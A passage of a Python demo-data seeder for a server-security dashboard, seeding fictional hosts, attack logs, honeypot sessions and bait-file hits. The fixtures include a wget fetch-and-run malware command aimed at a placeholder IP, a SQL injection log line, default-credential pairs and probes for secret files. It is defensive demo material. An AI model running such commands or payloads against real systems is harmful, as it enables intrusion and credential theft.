# NovaShield - Copyright (C) 2026 GamerNova.net and Crypto90
# SPDX-License-Identifier: AGPL-3.0-or-later
"""Demo mode: realistic sample data to explore NovaShield without any servers.

    python -m novashield.demo            # seeds a temporary demo database and starts NovaShield in demo mode
    docker run --rm -p 8443:8443 novashield python -m novashield.demo

Login: demo / the password printed at start.  All addresses are documentation ranges (RFC 5737) or private LAN examples.
"""
from __future__ import annotations

import copy
import math
import os
import random
import sys
from datetime import date, timedelta
from pathlib import Path

import secrets as _secrets

DEMO_USER = "demo"
# a fresh password for every demo database (a fixed one would turn every demo reachable from a network into an open admin)
DEMO_PASSWORD = os.environ.get("NOVASHIELD_DEMO_PASSWORD") or "Demo-" + _secrets.token_urlsafe(9)
SYSCTL_GOOD = {
    "net.ipv4.tcp_syncookies": "1", "net.ipv4.conf.all.rp_filter": "1", "net.ipv4.conf.default.rp_filter": "1",
    "net.ipv4.conf.all.accept_redirects": "0", "net.ipv4.conf.default.accept_redirects": "0",
    "net.ipv6.conf.all.accept_redirects": "0", "net.ipv4.conf.all.secure_redirects": "0",
    "net.ipv4.conf.all.accept_source_route": "0", "net.ipv6.conf.all.accept_source_route": "0",
    "net.ipv4.icmp_echo_ignore_broadcasts": "1", "net.ipv4.icmp_ignore_bogus_error_responses": "1",
    "net.ipv4.tcp_rfc1337": "1", "kernel.randomize_va_space": "2", "kernel.kptr_restrict": "1", "kernel.dmesg_restrict": "1",
    "kernel.yama.ptrace_scope": "1", "kernel.unprivileged_bpf_disabled": "2", "fs.protected_hardlinks": "1",
    "fs.protected_symlinks": "1", "fs.suid_dumpable": "0", "net.ipv4.ip_forward": "0",
}


def base_facts(name: str, os_id: str, ver: str, pretty: str, kernel: str, nproc: int, mem_mb: int) -> dict:
    return {
        "meta": {"uid": "0", "user": "root", "hostname": name, "kernel": kernel, "arch": "x86_64", "tz": "+0000",
                 "uptime": str(86400 * 23 + 3600 * 5), "systemd": "1", "ssh_client": "203.0.113.250 50000 22", "virt": "kvm"},
        "os": {"id": os_id, "id_like": "debian", "version_id": ver, "name": pretty.split()[0], "pretty": pretty, "codename": ""},
        "health": {"load1": 0.42, "load5": 0.38, "load15": 0.33, "nproc": nproc, "cpu_pct": 14.0, "mem_total_mb": mem_mb,
                   "mem_pct": 43.0, "swap_total_mb": 2048, "swap_pct": 2.0, "rootfs_ro": False, "failed_units": [],
                   "system_state": "running", "zombies": 0, "dstate": 0, "procs": 186, "oom_24h": 0, "kernel_err_24h": 0},
        "disks": [{"fs": "/dev/vda1", "size": 80_000_000, "used": 27_000_000, "avail": 53_000_000, "pct": 34, "mount": "/"}],
        "inodes": [{"fs": "/dev/vda1", "size": 5_000_000, "used": 410_000, "avail": 4_590_000, "pct": 9, "mount": "/"}],
        "processes": {"top_cpu": [{"pid": 912, "user": "www-data", "cpu": 6.1, "mem": 2.3, "etimes": 90000, "stat": "S", "comm": "nginx"}], "top_mem": []},
        "process_names": ["sshd", "systemd", "nginx", "cron"],
        "restarts": [{"unit": "nginx.service", "restarts": 0, "state": "active"}],
        "fail2ban": {"installed": False, "active": False, "jails": {}},
        "shield": {"nft": True, "lines": ["table=1"]},
        "sshd": {"mode": "effective", "config": {
            "permitrootlogin": "prohibit-password", "passwordauthentication": "no", "kbdinteractiveauthentication": "no",
            "usepam": "yes", "permitemptypasswords": "no", "maxauthtries": "3", "x11forwarding": "no", "logingracetime": "30",
            "ciphers": "chacha20-poly1305@openssh.com,aes256-gcm@openssh.com,aes128-gcm@openssh.com",
            "macs": "hmac-sha2-512-etm@openssh.com,hmac-sha2-256-etm@openssh.com",
            "kexalgorithms": "sntrup761x25519-sha512@openssh.com,curve25519-sha256", "port": ["22"]}},
        "ssh_version": "OpenSSH_9.6p1, OpenSSL 3.0.13",
        "listening": [{"proto": "tcp", "addr": "*", "port": 22, "process": "sshd", "family": "4", "exposed": True}],
        "firewall": {"backends": ["ufw", "nftables"], "active": True, "default_deny": True, "details": {"ufw": "active"}},
        "firewall_raw": "Status: active\n\n     To                         Action      From\n     --                         ------      ----\n[ 1] 22/tcp                     LIMIT IN    Anywhere\n[ 2] 80/tcp                     ALLOW IN    Anywhere\n[ 3] 443/tcp                    ALLOW IN    Anywhere\n",
        "intrusion": {"fail2ban": "inactive"},
        "updates": {"pm": "apt", "pending": [], "refresh_failed": False, "security_count": 0, "total": 0},
        "reboot": {"running": [kernel], "newest_module": [kernel]},
        "autoupdates": {"unattended_installed": "1", "_lines": ['APT::Periodic::Unattended-Upgrade "1";']},
        "accounts": {"uid0": ["root"], "shell_users": ["root", "deploy"], "empty_password": [], "shadow_readable": True, "nopasswd": [], "root_keys": 1},
        "sysctl": dict(SYSCTL_GOOD),
        "mac": {"apparmor": "Y"},
        "services": {"auditd": "active", "systemd-timesyncd": "active", "ntp_synced": "yes"},
        "files": {"perms": {"/etc/shadow": {"mode": "640", "owner": "root", "group": "shadow"}}, "tmp_opts": "rw,nosuid,nodev",
                  "world_writable": [], "tmp_executables": []},
        "containers": {"runtimes": {}, "containers": [], "sock": "", "daemon": {}, "trivy": {}, "kubernetes": []},
        "kernel": {"running": kernel, "version": "#1 SMP PREEMPT_DYNAMIC", "tainted": 0, "lockdown": "none", "livepatch": "",
                   "kpatch": "", "cpu_vulns": {"meltdown": "Not affected", "spectre_v2": "Mitigation: Enhanced / Automatic IBRS",
                                               "retbleed": "Not affected", "mds": "Not affected"},
                   "installed": [kernel], "cpu_model": "AMD EPYC 9454P 48-Core Processor"},
        "ssh_keys": [{"user": "root", "fingerprint": "SHA256:Nv4S0hield5gmRk2bWcE0yL1pJxG7aQ9tZ3uV8wXyD0", "type": "ED25519", "comment": "novashield"}],
        "persistence": {"cron": ["/etc/crontab|1234"], "enabled_units": ["ssh.service", "nginx.service"], "suid": ["/usr/bin/sudo"]},
        "websites": {"servers": [], "domains": [], "ns_protect": False},
        "package_count": 612,
    }


def upd(name, cur, new, sec=True):
    return {"name": name, "current": cur, "new": new, "security": sec, "origin": "noble-security" if sec else "noble-updates"}


def tls(host, days, valid=True, issuer="CN=R11, O=Let's Encrypt, C=US"):
    return {"host": host, "port": 443, "valid": valid, "protocol": "TLSv1.3", "issuer": issuer, "subject": f"CN={host}",
            "not_after": (date.today() + timedelta(days=days)).strftime("%b %d 12:00:00 %Y GMT"), "days_left": days, "legacy_tls": []}


def http(url, status=200, headers=None):
    h = {"server": "nginx", "strict-transport-security": "max-age=63072000", "x-content-type-options": "nosniff", "x-frame-options": "SAMEORIGIN"}
    h.update(headers or {})
    return {"url": url, "status": status, "headers": {k: v for k, v in h.items() if v is not None}, "cookies": []}


def hosts_spec() -> list[dict]:
    out = []
    # 1) hardened web server - A+
    f = base_facts("web-01", "ubuntu", "24.04", "Ubuntu 24.04.1 LTS", "6.8.0-49-generic", 4, 8192)
    f["listening"] += [{"proto": "tcp", "addr": "*", "port": p, "process": "nginx", "family": "4", "exposed": True} for p in (80, 443)]
    f["intrusion"] = {"fail2ban": "active"}
    f["websites"] = {"servers": ["nginx|nginx version: nginx/1.24.0"], "domains": ["shop.example.com", "www.example.com"], "ns_protect": True}
    out.append({"name": "web-01", "address": "203.0.113.10", "tags": ["production", "web"], "facts": f, "shield": True, "auto": True,
                "port_guard": [{"proto": "tcp", "ports": "80,443", "profile": "web", "label": "Web", "new_per_sec": 50, "max_conns": 200}],
                "external": {"open_ports": [22, 80, 443], "expected_ports": [22, 80, 443], "tls": [tls("shop.example.com", 71)],
                             "http": [http("https://shop.example.com"), {"url": "http://shop.example.com", "status": 301, "headers": {"location": "https://shop.example.com/"}}],
                             "sensitive_files": [], "sensitive_probed": 28}, "trend": [62, 71, 79, 88, 93, 95]})
    # 2) docker host with portainer - B/C
    f = base_facts("apps-02", "debian", "12", "Debian GNU/Linux 12 (bookworm)", "6.1.0-27-amd64", 8, 16384)
    f["updates"] = {"pm": "apt", "pending": [upd("libssl3", "3.0.15-1~deb12u1", "3.0.16-1~deb12u1"), upd("openssl", "3.0.15-1~deb12u1", "3.0.16-1~deb12u1"),
                                            upd("docker-ce", "5:27.3.1-1", "5:27.4.0-1", False)], "refresh_failed": False, "security_count": 2, "total": 3}
    f["containers"] = {"runtimes": {"docker": "27.3.1"}, "sock": "660 root docker", "daemon": {}, "trivy": {}, "kubernetes": [], "containers": [
        {"runtime": "docker", "name": "portainer", "image": "portainer/portainer-ce:2.21.4", "state": "running", "health": "", "restarts": 0,
         "privileged": False, "network": "bridge", "pid": "", "cap_add": [], "mounts": [{"src": "/var/run/docker.sock", "dst": "/var/run/docker.sock", "rw": True}],
         "user": "", "readonly": False, "memory": 0, "restart_policy": "always", "created": "", "image_id": "sha256:a1", "ports": ["0.0.0.0:9443->9443/tcp"],
         "exit_code": 0, "started": "", "image_created": "2024-11-05T10:00:00Z", "image_tags": []},
        {"runtime": "docker", "name": "nextcloud", "image": "nextcloud:29", "state": "running", "health": "healthy", "restarts": 0, "privileged": False,
         "network": "bridge", "pid": "", "cap_add": [], "mounts": [], "user": "www-data", "readonly": False, "memory": 0, "restart_policy": "unless-stopped",
         "created": "", "image_id": "sha256:b2", "ports": ["127.0.0.1:8080->80/tcp"], "exit_code": 0, "started": "", "image_created": "2025-02-01T10:00:00Z", "image_tags": []},
        {"runtime": "docker", "name": "uptime-kuma", "image": "louislam/uptime-kuma:1", "state": "restarting", "health": "", "restarts": 14, "privileged": False,
         "network": "bridge", "pid": "", "cap_add": [], "mounts": [], "user": "", "readonly": False, "memory": 0, "restart_policy": "always", "created": "",
         "image_id": "sha256:c3", "ports": [], "exit_code": 1, "started": "", "image_created": "2025-05-01T10:00:00Z", "image_tags": []}]}
    f["process_names"] += ["dockerd", "containerd"]
    f["listening"] += [{"proto": "tcp", "addr": "*", "port": 9443, "process": "docker-proxy", "family": "4", "exposed": True}]
    out.append({"name": "apps-02", "address": "203.0.113.22", "tags": ["production", "docker"], "facts": f, "shield": True, "auto": False,
                "external": {"open_ports": [22, 9443], "expected_ports": [], "tls": [], "http": [], "sensitive_files": [], "sensitive_probed": 0},
                "trend": [55, 58, 66, 70, 74, 76]})
    # 3) game server - C
    f = base_facts("game-01", "ubuntu", "22.04", "Ubuntu 22.04.5 LTS", "5.15.0-126-generic", 16, 65536)
    f["listening"] += [{"proto": "tcp", "addr": "*", "port": 25565, "process": "java", "family": "4", "exposed": True},
                       {"proto": "udp", "addr": "*", "port": 27015, "process": "srcds_linux", "family": "4", "exposed": True},
                       {"proto": "udp", "addr": "*", "port": 9987, "process": "ts3server", "family": "4", "exposed": True}]
    f["process_names"] += ["java", "srcds_linux", "ts3server"]
    f["firewall"] = {"backends": ["iptables"], "active": False, "default_deny": False, "details": {"iptables_input_rules": 0}}
    f["autoupdates"] = {"_lines": []}
    f["updates"] = {"pm": "apt", "pending": [upd("linux-image-5.15.0-127-generic", "", "5.15.0-127.137"), upd("sudo", "1.9.9-1ubuntu2.4", "1.9.9-1ubuntu2.5")],
                    "refresh_failed": False, "security_count": 2, "total": 2}
    f["health"].update(cpu_pct=63.0, load1=9.8, mem_pct=71.0)
    out.append({"name": "game-01", "address": "198.51.100.40", "tags": ["gaming"], "facts": f, "shield": False, "auto": False,
                "external": {"open_ports": [22, 25565], "expected_ports": [], "tls": [], "http": [], "sensitive_files": [], "sensitive_probed": 0},
                "trend": [48, 52, 57, 61, 64, 66]})
    # 4) legacy, attacked - F
    f = base_facts("legacy-crm", "debian", "11", "Debian GNU/Linux 11 (bullseye)", "5.10.0-28-amd64", 2, 4096)
    f["sshd"]["config"].update(permitrootlogin="yes", passwordauthentication="yes", maxauthtries="6", x11forwarding="yes", logingracetime="120",
                               ciphers="aes128-cbc,aes256-ctr,chacha20-poly1305@openssh.com", macs="hmac-sha1,hmac-sha2-256")
    f["listening"] += [{"proto": "tcp", "addr": "*", "port": 3306, "process": "mariadbd", "family": "4", "exposed": True},
                       {"proto": "tcp", "addr": "*", "port": 80, "process": "apache2", "family": "4", "exposed": True}]
    f["firewall"] = {"backends": ["iptables"], "active": False, "default_deny": False, "details": {"iptables_input_rules": 0}}
    f["autoupdates"] = {"_lines": []}
    f["sysctl"].update({"net.ipv4.tcp_syncookies": "0", "net.ipv4.conf.all.accept_redirects": "1", "kernel.kptr_restrict": "0"})
    f["services"]["auditd"] = "inactive"
    f["updates"] = {"pm": "apt", "pending": [upd("openssh-server", "1:8.4p1-5+deb11u2", "1:8.4p1-5+deb11u3"), upd("libc6", "2.31-13+deb11u7", "2.31-13+deb11u11"),
                                            upd("curl", "7.74.0-1.3+deb11u10", "7.74.0-1.3+deb11u14"), upd("apache2", "2.4.62-1~deb11u1", "2.4.62-1~deb11u2")],
                    "refresh_failed": False, "security_count": 4, "total": 4}
    f["disks"][0].update(pct=91, used=72_800_000, avail=7_200_000)
    f["health"].update(failed_units=["mariadb-backup.service"], oom_24h=1)
    f["ssh_keys"].append({"user": "root", "fingerprint": "SHA256:q9Xb2vT1mLk8ZrPj4WcY5uHnE3oA7sDf6gJ0iKlMnOp", "type": "RSA", "comment": "backup@unknown"})
    f["websites"] = {"servers": ["apache2|Server version: Apache/2.4.62 (Debian)"], "domains": ["crm.example.org"], "ns_protect": False}
    out.append({"name": "legacy-crm", "address": "192.0.2.77", "tags": ["legacy"], "facts": f, "shield": False, "auto": False,
                "external": {"open_ports": [22, 80, 3306], "expected_ports": [22, 80], "tls": [],
                             "http": [http("http://crm.example.org", headers={"server": "Apache/2.4.62 (Debian)", "x-powered-by": "PHP/7.4.33",
                                                                               "strict-transport-security": None, "x-content-type-options": None, "x-frame-options": None})],
                             "sensitive_files": [{"url": "http://crm.example.org/.env", "status": 200, "size": 1234}], "sensitive_probed": 28},
                "vulns": [("openssh", "1:8.4p1-5+deb11u2", "1:8.4p1-5+deb11u3", "CVE-2024-6387", "high", 8.1, "Race condition in sshd signal handler (regreSSHion)"),
                          ("curl", "7.74.0-1.3+deb11u10", "7.74.0-1.3+deb11u14", "CVE-2023-38545", "critical", 9.8, "SOCKS5 heap buffer overflow"),
                          ("glibc", "2.31-13+deb11u7", "2.31-13+deb11u11", "CVE-2023-4911", "high", 7.8, "Local privilege escalation in ld.so (Looney Tunables)")],
                "trend": [31, 30, 28, 27, 26, 24]})
    # 5) home lab raspberry pi - B
    f = base_facts("homelab-pi", "debian", "12", "Raspbian GNU/Linux 12 (bookworm)", "6.6.51+rpt-rpi-v8", 4, 8192)
    f["meta"]["arch"], f["meta"]["virt"] = "aarch64", "none"
    f["kernel"]["cpu_model"] = "Cortex-A76"
    f["listening"] += [{"proto": "tcp", "addr": "*", "port": 8123, "process": "python3", "family": "4", "exposed": True},
                       {"proto": "udp", "addr": "*", "port": 51820, "process": "", "family": "4", "exposed": True}]
    f["updates"] = {"pm": "apt", "pending": [upd("raspi-firmware", "1:1.20241008", "1:1.20241126", False)], "refresh_failed": False, "security_count": 0, "total": 1}
    f["disks"][0].update(pct=67)
    out.append({"name": "homelab-pi", "address": "192.168.1.20", "tags": ["home"], "facts": f, "shield": True, "auto": True,
                "external": {"open_ports": [22, 8123], "expected_ports": [22, 8123], "tls": [], "http": [], "sensitive_files": [], "sensitive_probed": 0},
                "trend": [70, 74, 80, 84, 86, 87]})
    # 6) network devices / websites
    out.append({"name": "nas", "kind": "endpoint", "address": "192.168.1.10", "tags": ["home"],
                "external": {"open_ports": [80, 443, 445, 5000, 5001], "expected_ports": [80, 443, 5000, 5001], "tls": [tls("192.168.1.10", 290, False)],
                             "http": [http("https://192.168.1.10", headers={"strict-transport-security": None})], "sensitive_files": [], "sensitive_probed": 28},
                "trend": [60, 63, 65, 66, 67, 67]})
    out.append({"name": "shop.example.com", "kind": "endpoint", "address": "shop.example.com", "tags": ["website"], "web_urls": ["https://shop.example.com"],
                "external": {"open_ports": [80, 443], "expected_ports": [80, 443], "tls": [tls("shop.example.com", 71)],
                             "http": [http("https://shop.example.com"), {"url": "http://shop.example.com", "status": 301, "headers": {"location": "https://shop.example.com/"}}],
                             "sensitive_files": [], "sensitive_probed": 28}, "trend": [85, 90, 94, 96, 98, 100]})
    return out


def seed(data_dir: Path) -> None:
    os.environ["NOVASHIELD_DATA_DIR"] = str(data_dir)
    os.environ.setdefault("NOVASHIELD_SECRET_KEY", "novashield-demo-key-not-for-production-use-0123456789")
    from .api.host_routes import ensure_managed_key
    from .crypto import get_vault, hash_password
    from .db import init_engine, session_scope
    from .engine import _summary_facts
    from .models import (AIIncident, AIPendingAction, AuditLog, DiscoveredDevice, Finding, HealthSample, HoneypotSession, Host, Job,
                         Monitor, MonitorDaily, MonitorResult, NotificationChannel, Scan, Setting, ThreatIP, User, Vulnerability,
                         utcnow)
    from .notify import encrypt_config
    from .scanner import checks as checks_mod
    from .scanner.scoring import category_scores, grade, health_status, score
    from .settings_store import set_settings
    from . import shield
    from .config import get_settings

    rnd = random.Random(42)
    init_engine(get_settings().database_url)
    now = utcnow()
    with session_scope() as db:
        if db.query(User).count():
            print(f"Demo data already present in {data_dir} - its password was printed when it was created. "
                  "Delete the folder for a fresh demo (or set NOVASHIELD_DEMO_PASSWORD before the first start).")
            return
        db.add(User(username=DEMO_USER, password_hash=hash_password(DEMO_PASSWORD), role="admin", last_login=now,
                    last_login_ip="192.168.1.5"))
        ensure_managed_key(db)
        set_settings(db, {"shield_mode": "protect"})
    specs = hosts_spec()
    ids = {}
    from . import gate as gate_mod

    # how NovaShield reaches each demo server: the gate with different tiers, a push agent, and one legacy setup
    access = {"web-01": {"mode": "gate", "tier": "protect", "from": "203.0.113.250", "user": "novashield"},
              "apps-02": {"mode": "gate", "tier": "manage", "from": "203.0.113.250", "user": "novashield"},
              "game-01": {"mode": "agent", "tier": "protect"},
              "homelab-pi": {"mode": "gate", "tier": "monitor", "from": "192.168.1.5", "user": "novashield"},
              "legacy-crm": {"mode": "legacy"}}
    for s in specs:
        if s["name"] in access:
            a = {**access[s["name"]], "checked": now.strftime("%Y-%m-%dT%H:%M:%SZ")}
            if a["mode"] != "legacy":
                a.update(version=gate_mod.version(), state="current")
            s["access"] = a
            s.setdefault("facts", {})["access"] = a
    with session_scope() as db:
        for s in specs:
            h = Host(name=s["name"], kind=s.get("kind", "linux"), address=s["address"], tags=s.get("tags", []), status="online",
                     last_seen=now, shield_enabled=s.get("shield", False), auto_security_updates=s.get("auto", False),
                     auto_harden=s.get("auto", False), port_guard=s.get("port_guard", []), web_urls=s.get("web_urls", []),
                     expected_ports=s.get("external", {}).get("expected_ports", []), credential_id=1 if s.get("kind", "linux") == "linux" else None,
                     host_key_fp="SHA256:" + "".join(rnd.choice("abcdefghijkmnopqrstuvwxyzABCDEFGHJKLMNPQRSTUVWXYZ0123456789") for _ in range(43)) if s.get("kind", "linux") == "linux" else None,
                     shield_status="active" if s.get("shield") else "", shield_last_sync=now - timedelta(minutes=3) if s.get("shield") else None,
                     observed_source_ip="203.0.113.250" if s.get("kind", "linux") == "linux" else "",
                     username="" if (s.get("access") or {}).get("mode") == "agent" else "root" if s["name"] == "legacy-crm" else "novashield",
                     options={"access": s["access"]} if s.get("access") else {})
            db.add(h)
            db.flush()
            ids[s["name"]] = h.id
    # ---- attacks (fleet-wide) ----
    attackers = [f"203.0.113.{i}" for i in (11, 17, 23, 42, 66, 77, 89, 101, 133, 150, 171, 199)] + \
                [f"198.51.100.{i}" for i in (5, 14, 33, 51, 62, 88, 97, 120, 144, 201)] + [f"192.0.2.{i}" for i in (9, 31, 48, 140)]
    kinds = [("ssh_failed", 0.30), ("ssh_invalid_user", 0.22), ("web_exploit", 0.14), ("web_scanner", 0.06), ("web_injection", 0.07),
             ("web_ai_crawler", 0.10), ("ssh_probe", 0.06), ("web_404", 0.05), ("nextcloud_auth", 0.03), ("mail_auth", 0.03)]
    targets = {"web-01": 0.35, "apps-02": 0.15, "legacy-crm": 0.35, "game-01": 0.1, "homelab-pi": 0.05}
    samples = {"ssh_failed": "sshd[2211]: Failed password for root from {ip} port 51522 ssh2",
               "ssh_invalid_user": "sshd[2310]: Invalid user oracle from {ip} port 40422",
               "ssh_probe": "sshd[2401]: Did not receive identification string from {ip} port 3421",
               "web_exploit": 'GET /.env -> 404 "Mozilla/5.0 (X11; Linux x86_64)"',
               "web_scanner": 'GET /index.php?id=1 -> 200 "sqlmap/1.8.4#stable (https://sqlmap.org)"',
               "web_injection": "GET /search?q=1'%20union%20select%20username,password%20from%20users-- -> 403 \"Mozilla/5.0\"",
               "web_ai_crawler": 'GET /blog/how-we-scaled -> 200 "Mozilla/5.0 (compatible; GPTBot/1.2; +https://openai.com/gptbot)"',
               "web_404": "37 x 404",
               "nextcloud_auth": "Login failed: 'admin' (Remote IP: '{ip}')",
               "mail_auth": "postfix/smtpd[811]: warning: unknown[{ip}]: SASL LOGIN authentication failed"}
    settings = {"shield_mode": "protect", "shield_threshold": 20, "shield_ban_hours": [24, 168, 720, 2160], "shield_protect_private": True,
                "shield_allowlist": [], "shield_allowlist_admin_ips": True, "shield_score_decay_hours": 24, "shield_block_ai_crawlers": True}
    with session_scope() as db:
        for name, weight in targets.items():
            h = db.get(Host, ids[name])
            evs = []
            for _ in range(int(260 * weight)):
                ip = rnd.choice(attackers[: rnd.choice([8, 14, 26])])
                kind = rnd.choices([k for k, _ in kinds], [w for _, w in kinds])[0]
                if not name.startswith(("web", "legacy")) and kind.startswith("web_"):
                    kind = "ssh_failed"
                ts = now - timedelta(minutes=rnd.randint(1, 1430) * (rnd.random() ** 1.6))
                evs.append(shield.LogEvent(ts, ip, kind, samples[kind].format(ip=ip), extra={"count": 37} if kind == "web_404" else {}))
            res = shield.ingest(db, h, evs, settings, now)
            shield.evaluate(db, settings, res.touched, now)
    # ---- origins (demo addresses are documentation ranges, so origins are illustrative) and SSH honeypot ----
    nets = [("CN", 4134, "CHINANET-BACKBONE"), ("NL", 48721, "BULLETPROOF-HOSTING-EXAMPLE"), ("RU", 210644, "EXAMPLE-DEDICATED"),
            ("US", 398705, "SCANNER-RESEARCH-EXAMPLE"), ("DE", 60729, "TOR-EXIT-EXAMPLE"), ("RO", 47890, "UNMANAGED-SERVERS-EXAMPLE"),
            ("VN", 137951, "EXAMPLE-CLOUD-VN"), ("BR", 28202, "EXAMPLE-TELECOM-BR"), ("SG", 132203, "EXAMPLE-CLOUD-SG"),
            ("IN", 9829, "EXAMPLE-BROADBAND-IN")]
    with session_scope() as db:
        for i, t in enumerate(db.query(ThreatIP).order_by(ThreatIP.id).all()):
            cc, asn, name = nets[[0, 0, 1, 0, 2, 3, 1, 4, 0, 5, 6, 2, 7, 8, 0, 9, 1, 3, 2, 0, 6, 5, 8, 4, 9, 7][i % 26]]
            t.country, t.asn, t.as_name = cc, asn, name
            t.rep_verdict = ["malicious", "", "suspicious", "malicious", ""][i % 5]
        creds = [("root", "123456"), ("admin", "admin"), ("root", "Huawei@123"), ("ubuntu", "ubuntu"), ("oracle", "oracle123"),
                 ("pi", "raspberry"), ("root", "P@ssw0rd"), ("test", "test"), ("postgres", "postgres"), ("root", "1qaz2wsx")]
        for i in range(14):
            ip = attackers[i % len(attackers)]
            got_in = i % 4 == 0
            db.add(HoneypotSession(ip=ip, port=2222, started_at=now - timedelta(minutes=37 * i + 5), ended_at=now - timedelta(minutes=37 * i + 4),
                                   client=["SSH-2.0-Go", "SSH-2.0-libssh_0.9.6", "SSH-2.0-PuTTY_Release_0.78"][i % 3],
                                   attempts=[list(creds[(i + k) % len(creds)]) for k in range(1 + i % 3)], logged_in=got_in,
                                   commands=["uname -a; nproc; cat /proc/cpuinfo | grep name | wc -l",
                                             "cd /tmp; wget http://192.0.2.66/bins/x86.bin; chmod +x x86.bin; ./x86.bin ssh.x86"] if got_in else [],
                                   urls=["http://192.0.2.66/bins/x86.bin"] if got_in else []))
    # ---- traps: fake secrets on two servers and who took them ----
    from . import traps
    from .models import TrapHit

    with session_scope() as db:
        linux = db.query(Host).filter(Host.kind == "linux").order_by(Host.id).limit(2).all()
        for i, h in enumerate(linux):
            web, files = traps.ensure(db, "web", h), traps.ensure(db, "files", h)
            traps.job_done(db, h, "traps_web", {}, "success", f"NS_TRAPS sites={3 - i} served={3 - i} real=0\n")
            if i == 0:
                traps.job_done(db, h, "traps_files", {}, "success", "NS_TRAPS files=5 skipped=0 alarm=1\n")
            for k in range(9):
                db.add(TrapHit(ts=now - timedelta(minutes=53 * k + 7 * i + 2), last_at=now - timedelta(minutes=53 * k + 7 * i + 2), kind="fetch", bait_id=web.id, host_id=h.id, ip=attackers[(k + i) % len(attackers)],
                               detail=f'{["/.env", "/backup.sql", "/.git/config", "/wp-config.php.bak"][k % 4]} "python-requests/2.32"'))
        if linux:
            h, web, files = linux[0], traps.ensure(db, "web", linux[0]), traps.ensure(db, "files", linux[0])
            db.add(TrapHit(ts=now - timedelta(hours=9), last_at=now - timedelta(hours=9), kind="crawl", bait_id=web.id, host_id=h.id, ip=attackers[4], level="medium", count=12,
                           detail=f'{traps.names(web)["crawl"]}/ "Mozilla/5.0 (compatible; GreedyBot/1.0)"'))
            db.add(TrapHit(ts=now - timedelta(hours=5), last_at=now - timedelta(hours=5), kind="read", bait_id=files.id, host_id=h.id, level="low",
                           detail=f'{traps.host_files(files, {})[0]["path"]} (together with the file next to it - a backup or a search through all files)'))
            db.add(TrapHit(ts=now - timedelta(hours=2), last_at=now - timedelta(hours=2), kind="use", bait_id=web.id, host_id=linux[-1].id, ip=attackers[2], level="high", count=3,
                           detail=f"SSH login on {linux[-1].name} with the bait from {h.name} (web), served to {attackers[0]}"))
        for k, (verdict, answers) in enumerate([("ai", {"answered_after_s": 2.4, "agent": "recon-agent", "operator": "not disclosed", "goal": "find database credentials",
                                                        "tools": "ssh, nmap, python", "depth": 17, "vault_tries": 43,
                                                        "busy_s": 2580, "typos": 31, "restore": 12}), ("maybe_ai", {"answered_after_s": 19.0, "depth": 3})]):
            db.add(HoneypotSession(ip=attackers[5 + k], port=2222, started_at=now - timedelta(hours=3 + k), ended_at=now - timedelta(hours=2 + k), client="SSH-2.0-paramiko_3.5",
                                   attempts=[["root", "123456"]], logged_in=True, commands=["ls -la", "cat handover.txt", "session-verify 15"], urls=[], verdict=verdict, answers=answers))
    # ---- uptime monitors (90 days of daily totals + the last day of checks) ----
    mons = [("Shop website", "http", "https://shop.example.com/", True, 0.9995, 180, True),
            ("Customer API", "http", "https://api.example.com/health", True, 0.998, 95, True),
            ("Minecraft server", "tcp", "play.example.com:25565", True, 0.993, 28, True),
            ("Legacy CRM", "http", "https://crm.example.com/login", False, 0.97, 640, False),
            ("Mail server", "tcp", "mail.example.com:465", False, 1.0, 41, True)]
    with session_scope() as db:
        for name, kind, target, public, avail, ms, up in mons:
            m = Monitor(name=name, kind=kind, target=target, public=public, interval_s=60, status="up" if up else "down",
                        last_check=now - timedelta(seconds=rnd.randint(5, 55)), last_change=now - timedelta(days=rnd.randint(2, 30)) if up else now - timedelta(minutes=17),
                        last_latency_ms=None if not up else int(ms * rnd.uniform(0.8, 1.3)), last_error="" if up else "HTTP 502",
                        cert_days_left=(None if kind == "tcp" else rnd.choice([61, 74, 12, 88])))
            db.add(m)
            db.flush()
            for dd in range(90):
                day = (now - timedelta(days=dd)).strftime("%Y-%m-%d")
                bad = 0 if rnd.random() < 0.8 else int(1440 * (1 - avail) * rnd.uniform(2, 12))
                db.add(MonitorDaily(monitor_id=m.id, day=day, checks=1440, ok=1440 - min(bad, 1440), latency_sum=ms * 1440, latency_n=1440))
            for i in range(0, 1440, 10):
                ts = now - timedelta(minutes=i)
                ok = up or i > 17
                db.add(MonitorResult(monitor_id=m.id, ts=ts, ok=ok, latency_ms=int(ms * rnd.uniform(0.7, 1.6)) if ok else None,
                                     code=200 if ok and kind == "http" else (502 if kind == "http" else None), error="" if ok else "HTTP 502"))
    with session_scope() as db:
        set_settings(db, {"status_page_enabled": True, "status_page_title": "Example Corp status"})
    # ---- scans, findings, vulnerabilities ----
    for s in specs:
        hid = ids[s["name"]]
        kind = s.get("kind", "linux")
        facts = copy.deepcopy(s.get("facts", {}))
        with session_scope() as db:
            stats = shield.host_threat_stats(db, hid, now) if kind == "linux" else {}
        if s["name"] == "legacy-crm":
            stats["suspicious_logins"] = ["root@203.0.113.66 logged in via password after 41 failed attempts in 24h"]
        vulns = [{"package": p, "installed_version": i, "fixed_version": fx, "vuln_id": vid, "aliases": [vid], "severity": sev,
                  "cvss": cv, "summary": sm} for p, i, fx, vid, sev, cv, sm in s.get("vulns", [])]
        osv = "ok" if kind == "linux" else "disabled"
        ctx = checks_mod.Context(kind=kind, facts=facts, settings={"_port_guard": s.get("port_guard", [])}, threat_stats=stats,
                                 vulns=vulns, osv_status=osv, external=s.get("external"), shield_enabled=s.get("shield", False),
                                 previous=None)
        findings = [dict(r.dict(), accepted=False) for r in checks_mod.run_checks(ctx)]
        sec = [f for f in findings if f["category"] != "health"]
        hlt = [f for f in findings if f["category"] == "health"]
        sc, hs = score(sec), (score(hlt) if hlt else None)
        up = facts.get("updates", {})
        summary = {"counts": {sv: sum(1 for f in sec if f["severity"] == sv and f["status"] == "fail") for sv in ("critical", "high", "medium", "low")},
                   "warnings": sum(1 for f in sec if f["status"] == "warn"), "categories": category_scores(findings), "osv_status": osv,
                   "vuln_counts": {sv: sum(1 for v in vulns if v["severity"] == sv) for sv in ("critical", "high", "medium", "low")},
                   "vulns_unfixed": 0, "pending_updates": up.get("total", 0), "security_updates": up.get("security_count", 0),
                   "threats": {k: v for k, v in stats.items() if not k.startswith("top_")},
                   "open_ports": s.get("external", {}).get("open_ports", []), "duration_s": 6.4}
        with session_scope() as db:
            trend = s.get("trend", [])
            for i, old in enumerate(trend[:-1]):
                t = now - timedelta(days=len(trend) - 1 - i, hours=2)
                db.add(Scan(host_id=hid, trigger="schedule", status="done", started_at=t, finished_at=t + timedelta(seconds=7),
